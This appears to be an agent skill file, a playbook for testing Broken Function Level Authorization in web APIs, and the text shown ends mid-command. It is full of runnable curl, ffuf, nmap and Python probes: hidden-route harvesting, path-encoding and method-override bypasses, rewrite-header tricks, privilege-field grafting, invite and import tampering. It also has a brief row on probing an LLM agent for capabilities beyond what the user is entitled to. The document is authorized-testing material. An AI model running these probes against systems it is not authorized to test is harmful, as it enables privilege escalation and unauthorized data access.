---
name: broken-function-level-authorization
category: vulnerabilities
aliases: ["broken-access-control", "access-control", "fla", "admin api with normal session", "admin page with user session"]
description: Executable BFLA procedure - build the actor x action matrix, harvest hidden routes, run the two-principal same-endpoint differential across verbs, transports and selectors, prove the action on durable state, and hand the evidence to the platform.
depends_on: [auth-matrix-systematic, authorization-semantics-review]
---

# Broken Function Level Authorization (BFLA)

BFLA is action-level authorization failure: a caller invokes a function (endpoint, mutation, admin
tool, job, RPC) it is not entitled to. It appears when enforcement differs across transports,
gateways, roles or encodings, or when a service trusts a client hint. The fix is always the same -
bind subject to action at the service that performs the action - which makes the test equally
specific: a lower-privileged principal performs the action, and the same endpoint with the
legitimate principal performs it in the same capture.

A principal reaches an object, function or field its role must not touch because the gate lives in
the frontend menu, a route prefix check, a permissive policy or a stale session. Four crossing shapes
are tested here, and each has a different proof minimum:

| Shape | Question | Proof minimum |
|---|---|---|
| Function | Can an ordinary principal call an admin-only action? | Cross-principal differential on the same endpoint: low principal succeeds, high principal succeeds, another low role fails |
| Field | Can an ordinary principal set an attribute its role must not set? | The smuggled field produces a durable change, read back from a second request |
| Trust boundary | Is authority taken from a client-controlled claim or header? | The same request with the value changed changes the server-side effect |
| Object selector | Does the action apply to a foreign object chosen by the caller? | The response contains the foreign object's data or the action changes it (object-level ownership is idor, which owns enumeration) |

Do not confuse BFLA with IDOR. IDOR is "same function, someone else's object". BFLA is "function the
role may not call at all". Many findings are both; report the root cause that carries the impact, and
list the other as a variant in the same report.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| UI-only enforcement | "Hiding the control enforces the action" | The button is absent or disabled but the endpoint answers | Call the API the UI would call; the rendered page is not evidence |
| Creation-time role check | "Role is validated when the user is created" | PATCH/PUT accepts `role`, `is_admin`, `permissions` after creation | Graft every privilege field into the update body |
| Route-level middleware | "The route prefix carries the check" | Alternate spelling, version or listener skips the middleware | Enumerate path and version variants of the same handler |
| Transport drift | "Middleware covers every listener" | The action works over GraphQL, gRPC, WebSocket or the mobile API while REST denies it | Run the same action on every transport |
| Gateway identity header | "The edge sets the identity header" | `X-User-Id`/`X-Role` changes the result next to a valid low token | Spoof and contradict identity headers |
| Feature flag as authorization | "The flag is the access control" | The endpoint answers with the flag off for the client | Call the endpoint directly; flip the flag client-side and re-test |
| Method and encoding | "Middleware is method and parser agnostic" | GET performs the write; form or multipart body skips the JSON validator | Method matrix and content-type matrix on the same action |
| Async job TOCTOU | "Creation authorization covers execution" | A job approved or finalized by a different principal still runs | Create as low, finalize as another session, replay the finalize |
| Import and deserialization | "Serialized attributes are re-validated on import" | Export JSON with `template`, `role`, `verified` set is accepted | Tamper the export and reimport |
| Multi-tenant selector | "The tenant comes from the token" | Swapping `org_id`/`tenant`/`program` id changes the target | Swap selectors with the same token |
| Lifecycle state | "Rejected, suspended or deleted revokes access" | The session or token still works after the status change | Replay after the status change |
| Documented permission matrix | "The docs describe what is enforced" | A documented "cannot" row still executes | Read the IAM/roles docs and test every denied cell |
| GraphQL resolver auth | "The top-level operation is authorized, so its fields are" | An admin field resolves inside an allowed operation, or under an alias | Alias, batch and nested-field smuggling |
| Per-mutation rate and auth | "Every mutation passes the same middleware" | Persisted queries (APQ) or batch arrays skip auth transforms | APQ hash and batch array tests |
| Client-returned privilege flag | "The server stored the verdict" | Flipping `is_active`/`can_*` in the response enables a write the server honours | Send the flag in the write body that the server reads |
| Internal RPC bridge | "Internal services trust upstream checks" | A user-cookie bridge reaches `*.admin.*`/`*.support.*` RPC methods | Inventory bridge endpoints and probe service paths |
| Agent capability | "The agent can only do what the user can" | An LLM tool fetches or acts beyond the user's entitlement | Ask the agent for the privileged capability through a legitimate request shape |
| Capability URL | "Revocation revokes the signed URL" | The captured signed URL still serves after access is revoked or transferred | Replay after revoke, then open it as another principal |
| Cache key | "The cached authorization decision is per user" | A second principal receives a cached response built for the first | Swap sessions on the same URL and compare bodies |
| Open-core split (CE/EE) | "Both editions run the same authorization chain" | The enterprise layer prepends its check, and the community path returns nil or no-op for an unhandled namespace or type | Compare the same action across edition-gated routes and namespace types |
| Third-party service keys | "A Sentry DSN or error-tracking write key is not an action surface" | The service's source-fetch or ingest feature becomes an SSRF or action gadget | Extract DSNs and write keys from CSP headers and bundles, then test the provider's fetch features |
| Google AIP host patterns | "Only the documented API host matters" | `*-pa.googleapis.com` and `clients6.google.com` expose the full CRUD surface seen in the network tab | Enumerate the AIP hosts from traffic, then run Test 4's `updateMask` matrix on them |

## What this skill owns

| Question | Owner |
|---|---|
| Function-level authorization across roles, transports and gateways | this skill |
| Object ownership and enumeration after a function is reachable | idor, bola-systematic-enumeration |
| The authorization predicate itself (defaults, derivable grants, route coverage) | authorization-semantics-review |
| Roles x endpoints x methods coverage sweep | auth-matrix-systematic |
| Routes with no authentication at all | auth-bypass, inconsistent-authentication |
| Tenancy axis and cross-tenant test matrix | cross-tenant-isolation |
| Extra fields bound into an object | mass-assignment |
| Delegation, invites, shares and second-order authority | authority-graph |
| Route and bundle harvesting mechanics | api-recon, js-analysis, attack-surface-analysis |
| CI workflow privilege and supply chain | cicd-security, ci-oidc-trust |
| Agent tool authority | agent-tool-abuse, llm-ai-security |

Ground rules:

- Two controlled principals minimum: an ordinary role and the role that is supposed to be
  privileged. A third low role makes the differential attribution stronger.
- The legitimate principal must succeed on the same endpoint in the same capture. Without that,
  a 200 from the low principal may be a public endpoint.
- A function that is documented as public is not BFLA. Read the product and program documentation
  before calling a 200 a bypass.
- Destructive actions are tested on objects you created, in the lowest environment the program
  allows. Prove approval/refund/delete on your own object, then state the foreign-object reach as a
  separate variant with the read-only evidence.

## Test 0: Principals, control request and the role matrix

```bash
TARGET=https://app.example
HOST=$(printf '%s' "$TARGET" | sed 's#^https*://##; s#/.*##')
env | grep -E '^(TARGET|HOST)='
# platform: obsidra_test_account(action="plan", host="app.example")
#           obsidra_test_account(action="register", host="app.example", max_accounts=2, roles=["user","admin"])
#           obsidra_test_account(action="list")   # account ids and role metadata
# log in as each principal; capture the token or cookie from the login response
curl -s -c /tmp/user.cookies -X POST "$TARGET/api/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$USER_EMAIL\",\"password\":\"$USER_PASSWORD\"}" -o /tmp/user_login.json -w 'login %{http_code}\n'
USER_TOKEN=$(jq -r '.access_token // .token // empty' /tmp/user_login.json)
printf 'user\t%s\nadmin\t%s\nanonymous\t\n' "$USER_TOKEN" "$ADMIN_TOKEN" > /tmp/tokens.tsv
wc -l /tmp/tokens.tsv
```

The control request is the exact request the privileged principal makes. Take it from the platform
recording rather than rebuilding it by hand, so headers, cookies and body are identical.

```bash
# platform: traffic_search(host="app.example", contains="admin", limit=10)
#           traffic_get(id="<row id>")   -> save the raw pair as /tmp/control.txt
# extract method, path, headers and body into a reusable request file
sed -n '1,200p' /tmp/control.txt
```

Read the documented role matrix and turn it into a test list. Permission documentation is the bug
specification: every cell that says "role X cannot do Y" is a request to send.

```bash
for p in /docs/roles /docs/permissions /docs/iam /help/en/articles/roles /api/docs/authorization; do
  printf '%-38s ' "$p"; curl -s -o "/tmp/doc_$(echo "$p" | tr '/' '_').html" -w '%{http_code} %{size_download}\n' "$TARGET$p"
done
grep -rhoiE '(admin|owner|editor|viewer|member|staff)[^.<]{0,80}(cannot|can not|not allowed|no access)[^.<]{0,120}' /tmp/doc_*.html | head -20
```

Write the matrix as a pipe-separated file with one row per action, so coverage is countable:

```bash
cat > /tmp/action_matrix.tsv <<'TSV'
action|endpoint|method|user_expected|admin_expected
list_users|/api/admin/users|GET|deny|allow
change_role|/api/users/{id}/role|PUT|deny|allow
export_all|/api/exports|POST|deny|allow
invite_manager|/api/orgs/{id}/invites|POST|deny|allow
billing_view|/api/billing/invoices|GET|deny|allow
TSV
awk -F '|' '{printf "%-16s %-32s %-6s %-14s %s\n", $1, $2, $3, $4, $5}' /tmp/action_matrix.tsv
```

## Test 1: Route and function inventory

You cannot test a function you have not found. Harvest routes from artifacts first, then verify
which ones answer for a low principal.

```bash
# 1. first-party JavaScript bundles and source maps
curl -s "$TARGET" -o /tmp/index.html
grep -oE '(src|href)="[^"]+\.js[^"]*"' /tmp/index.html | cut -d'"' -f2 | grep -E '^/' | sort -u > /tmp/js_urls.txt
while read -r js; do curl -s "$TARGET$js"; echo; done < /tmp/js_urls.txt > /tmp/all.js
grep -oE '[A-Za-z0-9_./-]+\.js\.map' /tmp/all.js | sort -u | head -20 > /tmp/maps.txt
while read -r map; do curl -s "$TARGET$map" | jq -r '.sources[]?' 2>/dev/null; done < /tmp/maps.txt >> /tmp/routes.txt
# 2. quoted paths and fetch targets in the bundles
grep -oE '"/[a-zA-Z0-9_./{}$:-]{2,}"' /tmp/all.js | tr -d '"' >> /tmp/routes.txt
# hidden admin and internal route names, and the feature-flag system gating them
grep -oE '/[a-zA-Z0-9_/-]*(admin|internal|staff|debug|manage)[a-zA-Z0-9_/-]*' /tmp/all.js | sort -u >> /tmp/routes.txt
grep -oiE '(featureFlag|feature_toggle|launchDarkly|flagsmith|unleash)[a-zA-Z0-9_".:]*' /tmp/all.js | head -20
grep -oE "'/[a-zA-Z0-9_./{}$:-]{2,}'" /tmp/all.js | tr -d "'" >> /tmp/routes.txt
grep -oE '`/[a-zA-Z0-9_./{}$:-]{2,}`' /tmp/all.js | tr -d '`' >> /tmp/routes.txt
sort -u /tmp/routes.txt -o /tmp/routes.txt; wc -l /tmp/routes.txt
# 3. OpenAPI and GraphQL surfaces
for p in /swagger.json /openapi.json /v3/api-docs /api-docs /swagger/v1/swagger.json /graphql; do
  printf '%-28s ' "$p"; curl -s -o "/tmp/spec_$(basename "$p")" -w '%{http_code} %{size_download}\n' "$TARGET$p"
done
jq -r '.paths | keys[]' /tmp/spec_swagger.json 2>/dev/null | head -40
# 4. robots and sitemap
curl -s "$TARGET/robots.txt"; curl -s "$TARGET/sitemap.xml" | grep -oE '<loc>[^<]+' | cut -c6- | head -40
# 5. historical routes
curl -s "http://web.archive.org/cdx/search/cdx?url=$HOST/*&output=text&fl=original&collapse=urlkey" \
  | sort -u > /tmp/cdx.txt; wc -l /tmp/cdx.txt
# 6. differential fuzz: a route that answers differently from the 404 page exists
BASE_HASH=$(curl -s "$TARGET/this-path-does-not-exist-$RANDOM" | sha256sum | cut -c1-12)
while read -r p; do
  code=$(curl -s -o /tmp/rb -w '%{http_code}' "$TARGET$p")
  hash=$(sha256sum /tmp/rb | cut -c1-12)
  if [ "$code" != "404" ] || [ "$hash" != "$BASE_HASH" ]; then printf '%s %s %s\n' "$code" "$hash" "$p"; fi
done < /tmp/routes.txt | head -60
```

Hidden and framework-default endpoints are a known list, not a guess. Walk the table for the stack
you fingerprinted; each row is a function to test.

| Framework or product | Default path | Why it is a BFLA target |
|---|---|---|
| Google AIP style APIs | `PATCH /v1/{collection}/{id}?updateMask=` | Field-level authorization is often missing while object auth works |
| Spring Boot Actuator | `/actuator/env`, `/actuator/gateway/routes`, `/actuator/shutdown` | Management actions and config disclosure on the same port |
| Django | `/admin/`, `/__debug__/` | Auto-generated admin with per-model permission gaps |
| Rails | `/admin`, `/cable` | Action Cable and Active Admin authorize per action inconsistently |
| PHP CMS | `/wp-admin/`, `/admin.php`, `/nova` | Admin panel exposed on a parallel host or path |
| Node/Express | `/debug`, `/status`, `/health`, `/metrics` | Debug routers registered without the auth middleware |
| GraphQL | `/graphql`, `/graphiql`, `/playground` | Introspection and mutations reachable without role checks |
| gRPC | `grpc.reflection.v1alpha.ServerReflection` | Reflection lists admin service methods |
| Kubernetes | `kubectl proxy` on 8001, dashboard on 30000+ | The proxy trusts localhost; dashboards ship with weak auth |
| InfluxDB/Chronograf | ports 8083, 8086, 8888 | Time-series admin UI with no auth by default |
| First-run setup | `/setup`, `/install`, `/onboarding`, `/account/register` | Reclaims admin on an already initialized product |

```bash
# management and debug surfaces, read-only probes (config files and discovery paths included)
for p in /actuator /actuator/env /actuator/gateway/routes /debug /status /metrics /server-status \
         /.env /.well-known/ /graphiql /playground /wp-admin/ /admin.php /nova /setup /install \
         /account/register; do
  printf '%-30s ' "$p"; curl -s -o /tmp/def.out -w '%{http_code} %{size_download}\n' "$TARGET$p"
done
# non-standard management ports on the same host
nmap -Pn -p 8001,8080,8083,8086,8443,8888,9090,30000 --open -oG /tmp/ports.txt "$HOST"
grep -E 'Ports:' /tmp/ports.txt
# TLS certificate CN on deployed cloud IPs, bounded to the authorized range; curl prints the subject
curl -sk -o /dev/null -w 'console %{http_code}\n' "https://$HOST:8443/"
curl -vkI "https://$HOST:8443/" 2>&1 | grep -iE 'subject:|issuer:|CN='
# openssl s_client -connect "$HOST:8443" -servername "$HOST" | openssl x509 -noout -subject   # same data

```

Mobile clients reveal function names the web UI never calls:

```bash
jadx -d /tmp/apk-src app.apk >/dev/null 2>&1
grep -rhoE '"/[a-zA-Z0-9_./{}$:-]{2,}"' /tmp/apk-src | tr -d '"' | sort -u | grep -Ei 'admin|internal|staff|manage|export' | head -40
```

Admin paths are worth a bounded brute force on each discovered host, because admin panels live on
hostnames and paths nobody links. Partner and vendor portals are their own surface: enumerate
`partnerdash.`, `portal.`, `vendors.` and `partners.` names, and treat an admin panel on a
sub-property (an admin panel reachable at a host such as `plus-website.shopifycloud.com/admin.php`
with no authentication) as a first-class target. Error pages
fingerprint the stack cheaply: trigger a 404 and a 500 and read the server and framework headers.

```bash
printf '%s\n' admin admin.php administrator manage internal staff console dashboard backend \
  | sed "s#^#$TARGET/#" > /tmp/adminpaths.txt
ffuf -u "$TARGET/FUZZ" -w /tmp/adminpaths.txt -mc all -fc 404 -of json -o /tmp/adminfuzz.json
jq -r '.results[] | "\(.status) \(.length) \(.url)"' /tmp/adminfuzz.json
```

Record the inventory as a fact before testing it, with counts, so coverage is auditable.

## Test 2: The same-endpoint differential

The matrix from Test 0 is a list of hypotheses; this test turns each row into a decision. One
harness, one row per principal, and the same URL, method, headers and body for every principal so
the only variable is the credential.

```bash
cat > /tmp/diff_matrix.py <<'PY'
import hashlib, sys, urllib.error, urllib.request

def call(url, token, method="GET", body=None, headers=None):
    hdrs = {"Authorization": "Bearer " + token} if token else {}
    hdrs.update(headers or {})
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            raw = r.read()
            return r.status, len(raw), hashlib.sha256(raw).hexdigest()[:10], raw[:100]
    except urllib.error.HTTPError as e:
        raw = e.read()
        return e.code, len(raw), hashlib.sha256(raw).hexdigest()[:10], raw[:100]

if __name__ == "__main__":
    url, method, tokens_file = sys.argv[1], sys.argv[2], sys.argv[3]
    body = sys.argv[4] if len(sys.argv) > 4 else None
    print(f"{'principal':14} {'status':6} {'bytes':6} sha10")
    for line in open(tokens_file):
        label, token = line.rstrip("\n").split("\t", 1)
        status, size, sha, head = call(url, token, method, body)
        print(f"{label:14} {status:<6} {size:<6} {sha}  {head[:60]!r}")
PY
python3 /tmp/diff_matrix.py "$TARGET/api/admin/users" GET /tmp/tokens.tsv
python3 /tmp/diff_matrix.py "$TARGET/api/users/$SELF_ID/role" PUT /tmp/tokens.tsv '{"role":"admin"}'
```

Read the rows against this decision table, which is the whole of BFLA triage:

| admin row | user row | anonymous row | Reading |
|---|---|---|---|
| 200 with data | 403/401 | 403/401 | Function is properly restricted. This is the control, not the finding |
| 200 with data | 200 with the same body | 403/401 | Candidate BFLA: the low principal performs the function |
| 200 with data | 200 with a different, smaller body | 403/401 | Function is reachable; scoping or field-level auth is the remaining question |
| 403 | 200 | 403/401 | Inverted check, still BFLA and usually less guarded than the first shape |
| 200 | 200 | 200 | No authentication at all: auth-bypass owns it, not this skill |
| 404/405 | 200 | 404 | Route existence depends on the caller (a routing bypass, see Test 3) |

A candidate becomes a finding only when both of these are true: the low principal's request
produced a server-side effect or returned another principal's data, and the product's own
documentation or UI describes the action as restricted. Confirm the effect with a second request
under the low principal, not by reading the first response alone.

```bash
# confirm the effect, not the status: read the state back as the low principal
curl -s -H "Authorization: Bearer $USER_TOKEN" "$TARGET/api/admin/users" -o /tmp/users.json
jq -r '.users[] | [.id, .email, .role] | @tsv' /tmp/users.json | head
# and read it back as the legitimate principal for the control
curl -s -H "Authorization: Bearer $ADMIN_TOKEN" "$TARGET/api/admin/users" | jq -r '.users | length'
```

Keep the exact pair for evidence. The platform recorder holds the request/response when the traffic
went through it; search both calls and bind them later. If a call went outside the recorder, save
`curl -D` output with the body and say so in the evidence.

```bash
# platform: traffic_search(host="app.example", contains="admin/users")
#           traffic_get(id="<row for the low-principal call>") and the admin control row
curl -s -D /tmp/low.headers -H "Authorization: Bearer $USER_TOKEN" "$TARGET/api/admin/users" -o /tmp/low.body
curl -s -D /tmp/ctl.headers -H "Authorization: Bearer $ADMIN_TOKEN" "$TARGET/api/admin/users" -o /tmp/ctl.body
head -1 /tmp/low.headers /tmp/ctl.headers
```

Do this on at least two transports or encodings for the same action before filing. A single REST
200 from a low principal can be a permissive endpoint by design; the same action succeeding on the
REST API while the mobile API or GraphQL says "forbidden" proves inconsistent enforcement, and two
encodings of one action that disagree is the strongest BFLA evidence there is.

## Test 3: Verb, path, version and encoding drift

The function exists once and may be routed many ways. Each route tuple below is a different
middleware stack, and usually one of them is the old, unguarded one.

```bash
# method matrix on one action, same body, same low token
for m in GET POST PUT PATCH DELETE OPTIONS HEAD; do
  printf '%-8s ' "$m"
  curl -s -o /tmp/m.out -w '%{http_code} %{size_download} allow=%header{allow}\n' \
    -X "$m" -H "Authorization: Bearer $USER_TOKEN" -H 'Content-Type: application/json' \
    -d '{"role":"admin"}' "$TARGET/api/users/$SELF_ID/role"
done
# method override headers and parameters: the middleware may authorize the outer POST only
for hdr in "X-HTTP-Method-Override: PUT" "X-HTTP-Method: PUT" "X-Method-Override: PUT"; do
  printf '%-32s ' "$hdr"
  curl -s -o /tmp/m.out -w '%{http_code} %{size_download}\n' -X POST -H "$hdr" \
    -H "Authorization: Bearer $USER_TOKEN" -H 'Content-Type: application/json' \
    -d '{"role":"admin"}' "$TARGET/api/users/$SELF_ID"
done
curl -s -o /tmp/m.out -w '_method param %{http_code} %{size_download}\n' -X POST \
  -H "Authorization: Bearer $USER_TOKEN" \
  -d '_method=PUT&role=admin' "$TARGET/api/users/$SELF_ID"
```

Path spelling is a routing input. Send the variants with `--path-as-is` so curl does not normalise
them before the server sees them.

```bash
for p in "/admin" "/admin/" "/admin/." "//admin" "/./admin" "/;/admin" "/admin;/" "/%2fadmin" \
         "/%2Fadmin/%2e%2e/" "/%61dmin" "/ADMIN" "/Admin" "/admin%00" "/admin%20" "/admin." \
         "/admin/..;/" "/admin/.;/users;jsessionid=1"; do
  code=$(curl -s -o /tmp/p.out -w '%{http_code}' --path-as-is -H "Authorization: Bearer $USER_TOKEN" "$TARGET$p")
  len=$(wc -c < /tmp/p.out)
  printf '%-28s %s %s\n' "$p" "$code" "$len"
done
```

Version and route shadowing: the same handler is often mounted twice, and the new middleware was
added to one mount only.

```bash
for p in /v1/admin/users /v2/admin/users /api/v1/admin/users /api/v2/admin/users \
         /internal/admin/users /admin/v1/users /legacy/admin/users /mobile/v1/admin/users; do
  printf '%-30s ' "$p"
  curl -s -o /tmp/v.out -w '%{http_code} %{size_download}\n' -H "Authorization: Bearer $USER_TOKEN" "$TARGET$p"
done
```

Content-type drift sends the same action through a parser whose middleware chain is different. JSON
is usually the guarded path; form, multipart, XML and even `text/plain` JSON are the shortcuts.

```bash
URL="$TARGET/api/users/$SELF_ID/role"
curl -s -o /tmp/c.out -w 'json       %{http_code} %{size_download}\n' -X PUT -H "Authorization: Bearer $USER_TOKEN" \
  -H 'Content-Type: application/json' -d '{"role":"admin"}' "$URL"
curl -s -o /tmp/c.out -w 'form       %{http_code} %{size_download}\n' -X PUT -H "Authorization: Bearer $USER_TOKEN" \
  -H 'Content-Type: application/x-www-form-urlencoded' -d 'role=admin' "$URL"
curl -s -o /tmp/c.out -w 'multipart  %{http_code} %{size_download}\n' -X PUT -H "Authorization: Bearer $USER_TOKEN" \
  -F 'role=admin' "$URL"
curl -s -o /tmp/c.out -w 'xml        %{http_code} %{size_download}\n' -X PUT -H "Authorization: Bearer $USER_TOKEN" \
  -H 'Content-Type: application/xml' -d '<user><role>admin</role></user>' "$URL"
curl -s -o /tmp/c.out -w 'text-json  %{http_code} %{size_download}\n' -X PUT -H "Authorization: Bearer $USER_TOKEN" \
  -H 'Content-Type: text/plain' -d '{"role":"admin"}' "$URL"
curl -s -o /tmp/c.out -w 'charset    %{http_code} %{size_download}\n' -X PUT -H "Authorization: Bearer $USER_TOKEN" \
  -H 'Content-Type: application/json;charset=utf-8' -d '{"role":"admin"}' "$URL"
```

Header-based routing is the same class from another direction: reverse proxies and frameworks trust
rewrite headers that a client can set.

```bash
for hdr in "X-Forwarded-Prefix: /admin" "X-Rewrite-URL: /admin/users" "X-Original-URL: /admin/users" \
           "X-Forwarded-Uri: /admin/users" "X-Original-Host: admin.example"; do
  printf '%-34s ' "$hdr"
  curl -s -o /tmp/h.out -w '%{http_code} %{size_download}\n' -H "$hdr" \
    -H "Authorization: Bearer $USER_TOKEN" "$TARGET/"
done
```

Edge versus core is the routing variant of the same defect: a load balancer or CDN rule enforces
auth for one path to a target group, while another rule, listener or the origin itself reaches the
same backend with fewer controls. Test the origin directly, with the correct Host and SNI, before
concluding the edge is the only door.

```bash
# direct origin with the real Host header and SNI (replace with the resolved origin IP)
curl -s -o /tmp/o.out -w 'origin-direct %{http_code} %{size_download}\n' \
  --resolve "$HOST:443:$ORIGIN_IP" "https://$HOST/api/admin/users" -H "Authorization: Bearer $USER_TOKEN"
# alternate listener or host rule to the same target group
curl -sk -o /tmp/o2.out -w 'alt-listener %{http_code} %{size_download}\n' \
  "https://$HOST:8443/api/admin/users" -H "Authorization: Bearer $USER_TOKEN"
```

A 200 with the same body as the privileged control settles it; a WAF block is a routing control, not
an authorization check, so report the differential you actually saw.

## Test 4: Selector and field tampering

Function-level auth can also be bypassed by changing who the function applies to or which attribute
it writes. These tests keep the same function and vary the selector or the body.

```bash
# tenant/org/program selector: same token, different selector, compare the effect
for org in "$ORG_A" "$ORG_B" "$ORG_C"; do
  printf 'org %-24s ' "$org"
  curl -s -o /tmp/s.out -w '%{http_code} %{size_download}\n' -X POST \
    -H "Authorization: Bearer $USER_TOKEN" -H 'Content-Type: application/json' \
    -d '{"name":"lab"}' "$TARGET/api/orgs/$org/settings"
done
# same with the admin token as the control
curl -s -o /tmp/s.out -w 'org-with-admin %{http_code} %{size_download}\n' -X POST \
  -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
  -d '{"name":"lab"}' "$TARGET/api/orgs/$ORG_B/settings"
```

Mass assignment is the field half of BFLA. The endpoint validates fields it knows and binds the ones
it does not, so graft every privilege-shaped field into a write you are allowed to make on your own
account, then read the account back.

```bash
python3 - > /tmp/graft.json <<'PY'
import json
fields = ["role", "roles", "is_admin", "admin", "permissions", "verified", "email_verified",
          "status", "plan", "tier", "mfa_enabled", "account_id", "org_id", "tenant_id",
          "template", "internal", "is_internal", "owner_id", "password", "approved"]
print(json.dumps({"name": "labuser", **{f: "admin" for f in fields}}))
PY
cat /tmp/graft.json | head -c 400
curl -s -X PATCH "$TARGET/api/users/$SELF_ID" -H "Authorization: Bearer $USER_TOKEN" \
  -H 'Content-Type: application/json' --data-binary @/tmp/graft.json -o /tmp/graft.out -w 'graft %{http_code} %{size_download}\n'
curl -s -H "Authorization: Bearer $USER_TOKEN" "$TARGET/api/me" | jq -c '{role, is_admin, verified, plan, org_id}'
# type confusion on a fixed enum: string versus array versus object
for body in '{"role":"admin"}' '{"role":["admin"]}' '{"role":{"0":"admin"}}' '{"roles":["admin","user"]}'; do
  printf '%-28s ' "$body"
  curl -s -o /tmp/t.out -w '%{http_code} %{size_download}\n' -X PATCH -H "Authorization: Bearer $USER_TOKEN" \
    -H 'Content-Type: application/json' -d "$body" "$TARGET/api/users/$SELF_ID"
done
```

A field that is read-only on your own account is the best field to try on a privileged target: the
200-with-no-effect response proves a server-side field check exists at that endpoint, which makes it
the first field to graft through the id-addressed variant (that object-level half belongs to idor;
the field half stays here).

AIP-style Google APIs expose field-level writes through `updateMask`. The object check can be
correct while the field check is missing, which is how a self-approval looks: the caller may update
its own organization, and the mask names a security-relevant field.

```bash
curl -s -X PATCH "$TARGET/v1/organizations/$ORG_ID?updateMask=status" \
  -H "Authorization: Bearer $USER_TOKEN" -H 'Content-Type: application/json' \
  -d '{"status":"APPROVED"}' -o /tmp/mask.out -w 'updateMask-status %{http_code} %{size_download}\n'
# the same call with the security-relevant field names this API uses
for field in status role tier plan verified permissions approval_state; do
  printf 'mask %-16s ' "$field"
  curl -s -o /tmp/mask.out -w '%{http_code} %{size_download}\n' -X PATCH \
    "$TARGET/v1/organizations/$ORG_ID?updateMask=$field" -H "Authorization: Bearer $USER_TOKEN" \
    -H 'Content-Type: application/json' -d "{\"$field\":\"APPROVED\"}"
done
```

Role grants travel through invite and permission endpoints more often than through user updates. The
missing check is usually "may this caller grant this role over this object", not "may this caller
reach this endpoint".

```bash
# invite your own mailbox to a target account you control but do not administer
curl -s -X POST "$TARGET/api/accounts/$SECOND_ACCOUNT_ID/invites" -H "Authorization: Bearer $USER_TOKEN" \
  -H 'Content-Type: application/json' -d '{"email":"lab-mailbox@example.test","role":"manager"}' \
  -o /tmp/invite.json -w 'invite %{http_code} %{size_download}\n'
jq -c '{id, role, email, link}' /tmp/invite.json
# accept it in a clean browser profile or session, then reload the target as the invited principal
curl -s -X POST "$TARGET/api/invites/$(jq -r .id /tmp/invite.json)/accept" -H "Authorization: Bearer $SECOND_ACCOUNT_TOKEN" \
  -o /tmp/accept.out -w 'accept %{http_code}\n'
curl -s -H "Authorization: Bearer $SECOND_ACCOUNT_TOKEN" "$TARGET/api/me" | jq -c '{role, orgs}'
```

Invite acceptance that confers a role is the grant; reaching profile fields afterwards is not impact
until a privileged field (payout, PII, unpublished content, member management) answers.

Export and import are a privilege boundary because the serialized document carries attributes the
importing role cannot set through normal endpoints.

```bash
curl -s "$TARGET/api/projects/$PROJECT_ID/export" -H "Authorization: Bearer $USER_TOKEN" -o /tmp/export.json
jq '.project.template = true | .project.role = "admin" | .project.permissions = ["all"]' /tmp/export.json > /tmp/export_tampered.json
curl -s -X POST "$TARGET/api/projects/import" -H "Authorization: Bearer $USER_TOKEN" \
  -F 'file=@/tmp/export_tampered.json' -o /tmp/import.out -w 'import %{http_code} %{size_download}\n'
curl -s -H "Authorization: Bearer $USER_TOKEN" "$TARGET/api/projects/$PROJECT_ID" | jq -c '{template, role, permissions}'
```

Registration that lets the client choose a tier is the same graft at signup time; test on a fresh
controlled address, never on an existing account.

```bash
curl -s -X POST "$TARGET/api/register" -H 'Content-Type: application/json' \
  -d '{"email":"lab-mailbox-2@example.test","password":"Lab-Passw0rd-1","role":"admin","plan":"enterprise"}' \
  -o /tmp/reg.out -w 'register %{http_code}\n'
jq -c '{role, plan, status}' /tmp/reg.out
```

Admin-set policy parameters that travel client-side (invite restrictions, SSO enforcement, domain
allowlists) are modified in transit: the server often trusts the forwarded policy value because it
was set by an admin somewhere else.

```bash
curl -s -X POST "$TARGET/api/invites" -H "Authorization: Bearer $USER_TOKEN" -H 'Content-Type: application/json' \
  -d '{"email":"lab-mailbox-3@example.test","role":"member","policy":{"allow_external":false,"require_sso":false}}' \
  -o /tmp/inv2.out -w 'policy-override %{http_code}\n'
jq -c '{role, policy}' /tmp/inv2.out
```

The page-permission shape is worth one explicit test: a permission endpoint that accepts a role and
a target from the caller, where the caller is not an admin of that target. The same shape appears as
a mutation endpoint that accepts a foreign `page_id` or `business_id` (an advertiser posting on any
page), so run the selector swap against every mutation that names an object id.

```bash
curl -s -X POST "$TARGET/api/pages/$PAGE_ID/userpermissions" -H "Authorization: Bearer $USER_TOKEN" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d "role=MANAGER&user=$SELF_ID&business=$BUSINESS_ID" -o /tmp/perm.out -w 'grant %{http_code} %{size_download}\n'
head -c 300 /tmp/perm.out
```

## Test 5: Client-layer gates and server-trusted flags

Everything the client enforces is a claim. The test is always the same: find what the client hides or
disables, then call the endpoint the client would call and see whether the server agrees.

```bash
# find the guards and the storage they read
curl -s "$TARGET/app.js" -o /tmp/app.js
grep -nE 'routeGuard|isUserLoggedIn|authRequired|localStorage|sessionStorage|userInfo|loggedIn|disabled' /tmp/app.js | head -20
# the API calls the page would make are in the bundle; call them with the low principal
grep -oE '"/api/[a-zA-Z0-9_./{}$:-]+"' /tmp/app.js | tr -d '"' | sort -u | head -40
```

Removing `disabled` in the browser or setting `localStorage.token` proves nothing on its own. The
proof is that the underlying endpoint executes for the low principal when called directly.

```bash
# a client-returned privilege flag is only a finding when a WRITE honours a client-supplied value
curl -s -H "Authorization: Bearer $USER_TOKEN" "$TARGET/api/payments/dashboard/v1/accounts/me" | jq -c '{is_active, can_export}'
curl -s -X POST "$TARGET/api/webhooks" -H "Authorization: Bearer $USER_TOKEN" -H 'Content-Type: application/json' \
  -d '{"url":"https://lab.example/hook","is_active":true,"can_export":true}' \
  -o /tmp/wh.out -w 'webhook-create %{http_code} %{size_download}\n'
jq -c '{id, is_active}' /tmp/wh.out 2>/dev/null || head -c 200 /tmp/wh.out
# feature-flagged endpoint with the flag off for this principal
curl -s -o /tmp/ff.out -w 'flagged-endpoint %{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $USER_TOKEN" "$TARGET/api/beta/admin-reports"
# tier parity: the gate is UI-only, the paid endpoint does not check the plan
curl -s -o /tmp/tier.out -w 'paid-endpoint %{http_code} %{size_download}\n' \
